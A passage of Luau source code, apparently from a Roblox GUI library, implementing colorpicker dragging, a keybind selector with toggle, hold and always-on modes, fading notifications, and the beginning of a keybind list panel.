                Items["HueDragger"]:Tween(TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2New(0, 0, HuePositionY, 0)})
                Items["AlphaDragger"]:Tween(TweenInfo.new(0.35, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Position = UDim2New(AlphaPositionX, 0, 0, 0)})
                Colorpicker:Update()
                Colorpicker:SetRainbow(Rainbow == true)
            end

            Items["Palette"]:Connect("InputBegan", function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    SlidingPalette = true

                    Colorpicker:SlidePalette(Input)

                    if PaletteChanged then
                        return
                    end

                    PaletteChanged = Input.Changed:Connect(function()
                        if Input.UserInputState == Enum.UserInputState.End then
                            SlidingPalette = false

                            PaletteChanged:Disconnect()
                            PaletteChanged = nil
                        end
                    end)
                end
            end)

            Items["HueInline"]:Connect("InputBegan", function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    SlidingHue = true

                    Colorpicker:SlideHue(Input)

                    if HueChanged then
                        return
                    end

                    HueChanged = Input.Changed:Connect(function()
                        if Input.UserInputState == Enum.UserInputState.End then
                            SlidingHue = false

                            HueChanged:Disconnect()
                            HueChanged = nil
                        end
                    end)
                end
            end)

            Items["Alpha"]:Connect("InputBegan", function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    SlidingAlpha = true

                    Colorpicker:SlideAlpha(Input)

                    if AlphaChanged then
                        return
                    end

                    AlphaChanged = Input.Changed:Connect(function()
                        if Input.UserInputState == Enum.UserInputState.End then
                            SlidingAlpha = false

                            AlphaChanged:Disconnect()
                            AlphaChanged = nil
                        end
                    end)
                end
            end)

            Library:Connect(UserInputService.InputChanged, function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseMovement then
                    if SlidingPalette then
                        Colorpicker:SlidePalette(Input)
                    end

                    if SlidingHue then
                        Colorpicker:SlideHue(Input)
                    end

                    if SlidingAlpha then
                        Colorpicker:SlideAlpha(Input)
                    end
                end
            end)

            Library:Connect(UserInputService.InputBegan, function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    if not Colorpicker.IsOpen then
                        return
                    end

                    if Library:IsMouseOverFrame(Items["ColorpickerWindow"]) then
                        return
                    end

                    Colorpicker:SetOpen(false)
                end
            end)

            Items["ColorpickerButton"]:Connect("MouseButton1Down", function()
                Colorpicker:SetOpen(not Colorpicker.IsOpen)
            end)

            Items["ColorpickerButton"]:Connect("MouseButton2Down", function()
                if Colorpicker.IsOpen then
                    Colorpicker:SetOpen(false)
                end
                Library:GetColorMenu():Open(Colorpicker)
            end)

            Items["RainbowButton"]:Connect("MouseButton1Down", function()
                Colorpicker:SetRainbow(not Colorpicker.Rainbow)
            end)

            if Data.Default then
                Colorpicker:Set(Data.Default, Data.Alpha)
            end

            Library.SetFlags[Colorpicker.Flag] = function(Value, Alpha, Rainbow)
                Colorpicker:Set(Value, Alpha, Rainbow)
            end

            return Colorpicker, Items
        end

        Library.CreateKeybind = function(self, Data)
            local Keybind = {
                Flag = Data.Flag,

                Key = "",
                Value = "",
                Mode = "",

                Toggled = false,
                IsOpen = false,

                Picking = false,
            }

            local Items = { } do
                Items["KeyButton"] = Instances:Create("TextButton", {
                    Parent = Data.Parent.Instance,
                    Name = "\0",
                    FontFace = Library:GetUIFont("Smallest Pixel-7") or Library.MenuFont,
                    TextColor3 = Library.Theme["Inactive Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "[NONE]",
                    AutoButtonColor = false,
                    BackgroundTransparency = 0,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.XY,
                    TextSize = 12,
                    BackgroundColor3 = Library.Theme["Element 2"],
                    Theme = {BackgroundColor3 = "Element 2"}
                })

                Instances:Create("UIGradient", {
                    Parent = Items["KeyButton"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["KeyButton"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIPadding", {
                    Parent = Items["KeyButton"].Instance,
                    Name = "\0",
                    PaddingBottom = UDimNew(0, 2),
                    PaddingRight = UDimNew(0, 5),
                    PaddingLeft = UDimNew(0, 6)
                })

                Items["KeyButton"]:OnHover(function()
                    Items["KeyButton"]:Tween(nil, {BackgroundColor3 = Library.Theme["Hovered Element"]})
                end)

                Items["KeyButton"]:OnHoverLeave(function()
                    Items["KeyButton"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element 2"]})
                end)

                Items["KeybindWindow"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = Library.UnusedHolder.Instance,
                    Name = "\0",
                    Position = UDim2New(0, 53, 0, 104),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Visible = false,
                    Size = UDim2New(0, 125, 0, 80),
                    BorderSizePixel = 2,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["KeybindWindow"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["KeybindWindow"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["KeybindWindow"].Instance,
                    Name = "\0",
                    Padding = UDimNew(0, 2),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })
            end

            local KeyListItem

            if Library.KeyList then
                KeyListItem = Library.KeyList:Add("", "")
            end

            local Modes = { }

            local Update = function()
                if not KeyListItem and Library.KeyList then
                    KeyListItem = Library.KeyList:Add("", "")
                end

                if not KeyListItem then
                    return
                end

                KeyListItem:SetText(Data.Name, Keybind.Mode, Keybind.Value)

                local Bound = Keybind.Value ~= "" and Keybind.Value ~= "None" and Keybind.Value ~= "[None]"
                KeyListItem:Set(Keybind.Toggled and Bound)
            end

            function Keybind:SetMode(Mode)
                Keybind.Mode = Mode

                Library.Flags[Keybind.Flag] = {
                    Mode = Keybind.Mode,
                    Key = Keybind.Key,
                    Toggled = Keybind.Toggled
                }

                if Data.Callback then
                    Library:SafeCall(Data.Callback, Keybind.Toggled)
                end

                Update()
            end

            local AddMode = function(Name)
                local ModeItems = { }

                ModeItems[Name] = Instances:Create("TextButton", {
                    Parent = Items["KeybindWindow"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(0, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AutoButtonColor = false,
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 0, 25),
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                local ModeButton = ModeItems[Name]

                ModeItems["Accent1"] = Instances:Create("Frame", {
                    Parent = ModeItems[Name].Instance,
                    Name = "\0",
                    Size = UDim2New(0, 1, 1, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundTransparency = 1,
                    BackgroundColor3 = FromRGB(166, 147, 243)
                })  ModeItems["Accent1"]:AddToTheme({BackgroundColor3 = "Accent"})

                ModeItems["Accent2"] = Instances:Create("Frame", {
                    Parent = ModeItems[Name].Instance,
                    Name = "\0",
                    Size = UDim2New(0, 1, 1, 0),
                    Position = UDim2New(0, 1, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    ZIndex = 2,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(110, 97, 161)
                })  ModeItems["Accent2"]:AddToTheme({BackgroundColor3 = "Dark Accent"})

                ModeItems["Text"] = Instances:Create("TextLabel", {
                    Parent = ModeItems[Name].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = FromRGB(166, 147, 243),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Name,
                    AnchorPoint = Vector2New(0, 0.5),
                    Size = UDim2New(0, 0, 0, 15),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 10, 0.5, -2),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })  ModeItems["Text"]:AddToTheme({TextColor3 = function()
                    return Library.Theme["Text"]
                end})

                ModeItems["Background"] = Instances:Create("Frame", {
                    Parent = ModeItems[Name].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIGradient", {
                    Parent = ModeItems["Background"].Instance,
                    Name = "\0",
                    Transparency = NumSequence{NumSequenceKeypoint(0, 0.956250011920929), NumSequenceKeypoint(0.06, 0.9750000238418579), NumSequenceKeypoint(0.739, 1), NumSequenceKeypoint(1, 1)}
                })

                function ModeItems:Toggle()
                    ModeItems.Accent1:Tween(nil, {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                    ModeItems.Accent2:Tween(nil, {BackgroundTransparency = 0, Size = UDim2New(0, 1, 1, 0)})
                    ModeItems.Text:ChangeItemTheme({TextColor3 = "Accent"})
                    ModeItems.Text:Tween(nil, {TextColor3 = Library.Theme.Accent})
                    ModeItems.Background:Tween(nil, {BackgroundTransparency = 0})

                    for Index, Value in Modes do
                        if Index ~= Name then
                            Value.Accent1:Tween(nil, {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                            Value.Accent2:Tween(nil, {BackgroundTransparency = 1, Size = UDim2New(0, 1, 0, 0)})
                            Value.Text:ChangeItemTheme({TextColor3 = function()
                                return Library.Theme["Text"]
                            end})
                            Value.Text:Tween(nil, {TextColor3 = Library.Theme["Text"]})
                            Value.Background:Tween(nil, {BackgroundTransparency = 1})
                        end
                    end
                end

                Library:Connect(ModeButton.Instance.MouseButton1Down, function()
                    ModeItems:Toggle()
                    Keybind:SetMode(Name)
                end)

                Modes[Name] = ModeItems
                return ModeItems
            end

            local CompareVectors = function(PointA, PointB)
                return (PointA.X < PointB.X) or (PointA.Y < PointB.Y)
            end

            local IsClipped = function(Object, Column)
                local Parent = Column

                local BoundryTop = Parent.AbsolutePosition
                local BoundryBottom = BoundryTop + Parent.AbsoluteSize

                local Top = Object.AbsolutePosition
                local Bottom = Top + Object.AbsoluteSize

                return CompareVectors(Top, BoundryTop) or CompareVectors(BoundryBottom, Bottom)
            end

            Items["KeyButton"]:Connect("Changed", function(Property)
                if Property == "AbsolutePosition" and Keybind.IsOpen then
                    Keybind.IsOpen = not IsClipped(Items["KeybindWindow"].Instance, Data.Section.Items["Outline"].Instance.Parent)
                    Items["KeybindWindow"].Instance.Visible = Keybind.IsOpen
                end
            end)

            AddMode("Toggle")
            AddMode("Hold")
            AddMode("Always On")

            function Keybind:Get()
                return Keybind.Key, Keybind.Mode, Keybind.Toggled
            end

            function Keybind:Set(Key)
                if StringFind(tostring(Key), "Enum") then
                    Keybind.Key = tostring(Key)

                    Key = Key.Name == "Backspace" and "None" or Key.Name

                    local KeyString = Keys[Keybind.Key] or StringGSub(Key, "Enum.", "") or "None"
                    local TextToDisplay = "["..StringGSub(StringGSub(KeyString, "KeyCode.", ""), "UserInputType.", "").."]" or "[None]"

                    Keybind.Value = TextToDisplay
                    Items["KeyButton"].Instance.Text = TextToDisplay

                    Library.Flags[Keybind.Flag] = {
                        Mode = Keybind.Mode,
                        Key = Keybind.Key,
                        Toggled = Keybind.Toggled
                    }

                    if Data.Callback then
                        Library:SafeCall(Data.Callback, Keybind.Toggled)
                    end

                    Update()
                elseif type(Key) == "table" then
                    local RealKey = Key.Key == "Backspace" and "None" or Key.Key
                    Keybind.Key = tostring(Key.Key)

                    if Key.Mode then
                        Modes[Key.Mode]:Toggle()
                        Keybind:SetMode(Key.Mode)
                    else
                        Modes["Toggle"]:Toggle()
                        Keybind:SetMode("Toggle")
                    end

                    local KeyString = Keys[Keybind.Key] or StringGSub(tostring(RealKey), "Enum.", "") or RealKey
                    local TextToDisplay = KeyString and StringGSub(StringGSub(KeyString, "KeyCode.", ""), "UserInputType.", "") or "[None]"

                    TextToDisplay = "["..StringGSub(StringGSub(KeyString, "KeyCode.", ""), "UserInputType.", "").."]"

                    Keybind.Value = TextToDisplay
                    Items["KeyButton"].Instance.Text = TextToDisplay

                    if Data.Callback then
                        Library:SafeCall(Data.Callback, Keybind.Toggled)
                    end

                    Update()
                elseif TableFind({"Toggle", "Hold", "Always On"}, Key) then
                    Modes[Key]:Toggle()
                    Keybind:SetMode(Key)

                    if Data.Callback then
                        Library:SafeCall(Data.Callback, Keybind.Toggled)
                    end

                    Update()
                end

                Keybind.Picking = false
            end

            local Debounce = false
            local RenderStepped

            function Keybind:SetOpen(Bool)
                if Debounce then
                    return
                end

                Keybind.IsOpen = Bool

                Debounce = true

                if Keybind.IsOpen then
                    Items["KeybindWindow"].Instance.Visible = true
                    Items["KeybindWindow"].Instance.Parent = Library.Holder.Instance

                    RenderStepped = RunService.RenderStepped:Connect(function()
                        Items["KeybindWindow"].Instance.Position = UDim2New(
                            0,
                            Items["KeyButton"].Instance.AbsolutePosition.X,
                            0,
                            Items["KeyButton"].Instance.AbsolutePosition.Y + Items["KeyButton"].Instance.AbsoluteSize.Y + 65
                        )
                    end)

                    for Index, Value in Library.OpenFrames do
                        Value:SetOpen(false)
                    end

                    Library.OpenFrames[Keybind] = Keybind
                else
                    if Library.OpenFrames[Keybind] then
                        Library.OpenFrames[Keybind] = nil
                    end

                    if RenderStepped then
                        RenderStepped:Disconnect()
                        RenderStepped = nil
                    end
                end

                local Descendants = Items["KeybindWindow"].Instance:GetDescendants()
                TableInsert(Descendants, Items["KeybindWindow"].Instance)

                local NewTween

                for Index, Value in Descendants do
                    local TransparencyProperty = Tween:GetProperty(Value)

                    if not TransparencyProperty then
                        continue
                    end

                    if type(TransparencyProperty) == "table" then
                        for _, Property in TransparencyProperty do
                            NewTween = Tween:FadeItem(Value, Property, Bool, Library.FadeSpeed)
                        end
                    else
                        NewTween = Tween:FadeItem(Value, TransparencyProperty, Bool, Library.FadeSpeed)
                    end
                end

                NewTween.Tween.Completed:Connect(function()
                    Debounce = false
                    Items["KeybindWindow"].Instance.Visible = Keybind.IsOpen
                    task.wait(0.2)
                    Items["KeybindWindow"].Instance.Parent = not Keybind.IsOpen and Library.UnusedHolder.Instance or Library.Holder.Instance
                end)
            end

            function Keybind:Press(Bool)
                if Keybind.Mode == "Toggle" then
                    Keybind.Toggled = not Keybind.Toggled
                elseif Keybind.Mode == "Hold" then
                    Keybind.Toggled = Bool
                elseif Keybind.Mode == "Always On" then
                    Keybind.Toggled = true
                end

                Library.Flags[Keybind.Flag] = {
                    Mode = Keybind.Mode,
                    Key = Keybind.Key,
                    Toggled = Keybind.Toggled
                }

                if Data.Callback then
                    Library:SafeCall(Data.Callback, Keybind.Toggled)
                end

                Update()
            end

            Items["KeyButton"]:Connect("MouseButton1Click", function()
                Keybind.Picking = true

                Items["KeyButton"].Instance.Text = "."
                Library:Thread(function()
                    local Count = 1

                    while true do
                        if not Keybind.Picking then
                            break
                        end

                        if Count == 4 then
                            Count = 1
                        end

                        Items["KeyButton"].Instance.Text = Count == 1 and "." or Count == 2 and ".." or Count == 3 and "..."
                        Count += 1
                        task.wait(0.35)
                    end
                end)

                local InputBegan
                InputBegan = UserInputService.InputBegan:Connect(function(Input)
                    if Input.UserInputType == Enum.UserInputType.Keyboard then
                        Keybind:Set(Input.KeyCode)
                    else
                        Keybind:Set(Input.UserInputType)
                    end

                    InputBegan:Disconnect()
                    InputBegan = nil
                end)
            end)

            Items["KeyButton"]:Connect("MouseButton2Down", function()
                Keybind:SetOpen(not Keybind.IsOpen)
            end)

            Library:Connect(UserInputService.InputBegan, function(Input)
                if Keybind.Value == "None" then
                    return
                end

                if tostring(Input.KeyCode) == Keybind.Key then
                    if Keybind.Mode == "Toggle" then
                        Keybind:Press()
                    elseif Keybind.Mode == "Hold" then
                        Keybind:Press(true)
                    elseif Keybind.Mode == "Always On" then
                        Keybind:Press(true)
                    end
                elseif tostring(Input.UserInputType) == Keybind.Key then
                    if Keybind.Mode == "Toggle" then
                        Keybind:Press()
                    elseif Keybind.Mode == "Hold" then
                        Keybind:Press(true)
                    elseif Keybind.Mode == "Always On" then
                        Keybind:Press(true)
                    end
                end

                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    if not Keybind.IsOpen then
                        return
                    end

                    if Library:IsMouseOverFrame(Items["KeybindWindow"]) then
                        return
                    end

                    Keybind:SetOpen(false)
                end
            end)

            Library:Connect(UserInputService.InputEnded, function(Input)
                if Keybind.Value == "None" then
                    return
                end

                if tostring(Input.KeyCode) == Keybind.Key then
                    if Keybind.Mode == "Hold" then
                        Keybind:Press(false)
                    elseif Keybind.Mode == "Always On" then
                        Keybind:Press(true)
                    end
                elseif tostring(Input.UserInputType) == Keybind.Key then
                    if Keybind.Mode == "Hold" then
                        Keybind:Press(false)
                    elseif Keybind.Mode == "Always On" then
                        Keybind:Press(true)
                    end
                end
            end)

            if Data.Default then
                Keybind:Set({
                    Mode = Data.Mode or "Toggle",
                    Key = Data.Default,
                })
            end

            Library.SetFlags[Keybind.Flag] = function(Value)
                Keybind:Set(Value)
            end

            return Keybind, Items
        end

        Library.NotifTime = Library.NotifTime or 4

        Library.Notification = function(self, Name, Duration, Color)
            Color = Color or Library.Theme.Accent
            Duration = Library.NotifTime or Duration or 4
            local Items = { } do
                Items["Notification"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Inline"},
                    Parent = Library.NotifHolder.Instance,
                    Name = "\0",
                    ClipsDescendants = true,
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.XY,
                    BackgroundColor3 = Library.Theme["Inline"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Items["Accent1"] = Instances:Create("Frame", {
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    Size = UDim2New(0, 1, 1, 10),
                    Position = UDim2New(0, -8, 0, -7),
                    BorderColor3 = FromRGB(0, 0, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = Color
                })

                Items["Accent2"] = Instances:Create("Frame", {
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    Size = UDim2New(0, 1, 1, 10),
                    Position = UDim2New(0, -7, 0, -7),
                    BorderColor3 = FromRGB(0, 0, 0),
                    ZIndex = 2,
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library:GetDarkerColor(Color, 1.35)
                })

                Items["Background"] = Instances:Create("Frame", {
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, -8, 0, -7),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 1, 10),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Background"].Instance,
                    Name = "\0",
                    Transparency = NumSequence{NumSequenceKeypoint(0, 0.90625), NumSequenceKeypoint(0.075, 0.9437500238418579), NumSequenceKeypoint(0.427, 0.981249988079071), NumSequenceKeypoint(0.739, 1), NumSequenceKeypoint(1, 1)}
                })

                Items["Timer"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Accent"},
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 1),
                    Position = UDim2New(0, -8, 1, 0),
                    Size = UDim2New(1, 16, 0, 1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    ZIndex = 3,
                    BackgroundColor3 = Library.Theme["Accent"]
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    Position = UDim2New(0, 0, 0, -4),
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Name,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.XY,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Notification"].Instance,
                    Name = "\0",
                    PaddingTop = UDimNew(0, 7),
                    PaddingBottom = UDimNew(0, -12),
                    PaddingRight = UDimNew(0, 8),
                    PaddingLeft = UDimNew(0, 8)
                })
            end

            local OldSize = Items["Notification"].Instance.AbsoluteSize
            Items["Notification"].Instance.BackgroundTransparency = 1
            Items["Notification"].Instance.Size = UDim2New(0, 0, 0, 25)

            for Index, Value in Items["Notification"].Instance:GetDescendants() do
                if Value:IsA("UIStroke") then
                    Value.Transparency = 1
                elseif Value:IsA("TextLabel") then
                    Value.TextTransparency = 1
                elseif Value:IsA("Frame") then
                    Value.BackgroundTransparency = 1
                end
            end

            task.wait(0.2)

            Items["Notification"].Instance.AutomaticSize = Enum.AutomaticSize.Y
            local TweenInfoq = TweenInfo.new(0.55, Enum.EasingStyle.Exponential, Enum.EasingDirection.Out)

            Library:Thread(function()
                Items["Notification"]:Tween(TweenInfoq, {BackgroundTransparency = 0, Size = UDim2New(0,  OldSize.X, 0, OldSize.Y)})

                task.wait(0.06)

                for Index, Value in Items["Notification"].Instance:GetDescendants() do
                    if Value:IsA("UIStroke") then
                        Tween:Create(Value, TweenInfoq, {Transparency = 0}, true)
                    elseif Value:IsA("TextLabel") then
                        Tween:Create(Value, TweenInfoq, {TextTransparency = 0}, true)
                    elseif Value:IsA("Frame") then
                        Tween:Create(Value, TweenInfoq, {BackgroundTransparency = 0}, true)
                    end
                end

                Items["Timer"]:Tween(TweenInfo.new(Duration, Enum.EasingStyle.Linear, Enum.EasingDirection.Out), {Size = UDim2New(0, 0, 0, 1)})

                task.delay(Duration, function()
                    for Index, Value in Items["Notification"].Instance:GetDescendants() do
                        if Value:IsA("UIStroke") then
                            Tween:Create(Value, TweenInfoq, {Transparency = 1}, true)
                        elseif Value:IsA("TextLabel") then
                            Tween:Create(Value, TweenInfoq, {TextTransparency = 1}, true)
                        elseif Value:IsA("Frame") then
                            Tween:Create(Value, TweenInfoq, {BackgroundTransparency = 1}, true)
                        end
                    end

                    task.wait(0.06)
                    Items["Notification"]:Tween(TweenInfoq, {BackgroundTransparency = 1, Size = UDim2New(0, 0, 0, 0)})

                    task.wait(0.5)
                    Items["Notification"]:Clean()
                end)
            end)
        end

        local KeybindTweenInfo = TweenInfo.new(0.55, Enum.EasingStyle.Exponential, Enum.EasingDirection.Out)

        Library.KeybindList = function(self)
            local KeybindList = { Keys = { } }
            Library.KeyList = KeybindList

            local Style, Enabled = "Normal", true
            KeybindList.Style = Style

            local Items = { } do
                Items["KeybindsList"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = Library.Holder.Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 10, 0.5, 0),
                    Size = UDim2New(0, 78, 0, 53),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    ClipsDescendants = true,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["KeybindsList"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["KeybindsList"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIPadding", {
                    Parent = Items["KeybindsList"].Instance,
                    Name = "\0",
                    PaddingTop = UDimNew(0, 10),
                    PaddingBottom = UDimNew(0, 12),
                    PaddingRight = UDimNew(0, 10),
                    PaddingLeft = UDimNew(0, 10)
                })

                Items["Liner"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Accent"},
                    Parent = Items["KeybindsList"].Instance,
                    Name = "\0",
                    AnchorPoint = Vector2New(1, 0),
                    Position = UDim2New(1, 1, 0, 0),
                    Size = UDim2New(1, 2, 0, 2),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Accent"]
                })

                Instances:Create("ImageLabel", {
                    Theme = {ImageColor3 = "Glow"},
                    Parent = Items["Liner"].Instance,
                    Name = "\0",
                    ImageColor3 = Library.Theme["Glow"],
                    ScaleType = Enum.ScaleType.Slice,
                    ImageTransparency = Library.GlowTransparency,
                    Size = UDim2New(1, 25, 1, 25),
                    AnchorPoint = Vector2New(0.5, 0.5),
                    Image = "http://www.roblox.com/asset/?id=18245826428",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0.5, 0, 0.5, 0),
                    BorderSizePixel = 0,
                    SliceCenter = Rect.new(Vector2.new(21, 21), Vector2.new(79, 79))
                })

                Items["Inline"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Inline"},
                    Parent = Items["KeybindsList"].Instance,
                    Name = "\0",
                    Size = UDim2New(0, 8, 0, 25),
                    Position = UDim2New(0, 0, 0, 6),
                    ClipsDescendants = true,
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Inline"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Inline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Inline"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Items["Content"] = Instances:Create("Frame", {
                    Parent = Items["Inline"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 0, 0, 0),
                    Size = UDim2New(0, 0, 0, 25),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Title"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Content"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    Visible = false,
                    TextSize = 12,
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    Size = UDim2New(0, 0, 0, 14),
                    Position = UDim2New(0, 8, 0, 6),
                    TextXAlignment = Enum.TextXAlignment.Left,
                    TextYAlignment = Enum.TextYAlignment.Center,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })
            end

            Items["Widget"] = Instances:Create("Frame", {
                Parent = Library.Holder.Instance,
                Name = "\0",
                BackgroundTransparency = 1,
                BorderSizePixel = 0,
                AnchorPoint = Vector2New(0.5, 0),
                Position = UDim2New(0.5, 0, 0.5, 70),
                Size = UDim2New(0, 420, 0, 0),
                AutomaticSize = Enum.AutomaticSize.Y,
                Visible = false,
                ZIndex = 300
            })

            Instances:Create("UIListLayout", {
                Parent = Items["Widget"].Instance,
                Name = "\0",
                Padding = UDimNew(0, 2),
                HorizontalAlignment = Enum.HorizontalAlignment.Center,
                SortOrder = Enum.SortOrder.LayoutOrder
            })

            Library:RaiseZ(Items["KeybindsList"], 50)
            Items["KeybindsList"]:MakeDraggable()

            local WidgetIn = TweenInfo.new(0.45, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
            local WidgetPopIn = TweenInfo.new(0.5, Enum.EasingStyle.Back, Enum.EasingDirection.Out)
            local WidgetOut = TweenInfo.new(0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.In)
            local WidgetPopOut = TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.In)

            local FormatKeyText = function(Name, Mode, Key)
                Key = tostring(Key or "")

                if Key ~= "" and Key ~= "None" and Key ~= "[None]" then
